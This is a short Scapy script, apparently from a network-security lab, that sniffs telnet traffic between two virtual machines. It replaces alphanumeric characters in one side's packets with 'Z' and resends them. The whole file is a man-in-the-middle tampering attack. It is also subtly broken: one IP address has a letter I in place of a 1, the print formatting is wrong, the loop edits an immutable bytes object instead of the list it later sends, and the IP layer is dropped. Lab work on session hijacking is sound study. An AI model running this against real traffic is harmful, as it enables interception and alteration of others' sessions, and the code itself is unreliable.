#!/usr/bin/python3
from scapy.all import *

VM02_IP = "172.16.0.3"
VM03_IP = "I72.16.0.2"

def spoof_pkt(pkt):
    if pkt[IP].src == VM02_IP and pkt[IP].dst == VM03_IP and pkt[TCP].payload:
        data = pkt[TCP].payload.load
        print("*** %s, length: %d", (data, len(data)))

        newpkt = pkt[TCP]
        del(newpkt.chksum)
        del(newpkt[TCP].payload)
        del(newpkt[TCP].chksum)

        data_list = list(data)

        #changing input values to zzzz 
        for i in range(0, len(data_list)):
            if chr(data_list[i]).isalnum():
                    data[i] = ord('Z')

        newdata = bytes(data_list)

        send(newpkt / newdata)

    elif pkt[IP].src == VM03_IP and pkt[IP].dst == VM02_IP:
        send(pkt[IP])

sniff(filter="tcp port 23 and not host 172.16.0.4", prn = spoof_pkt)
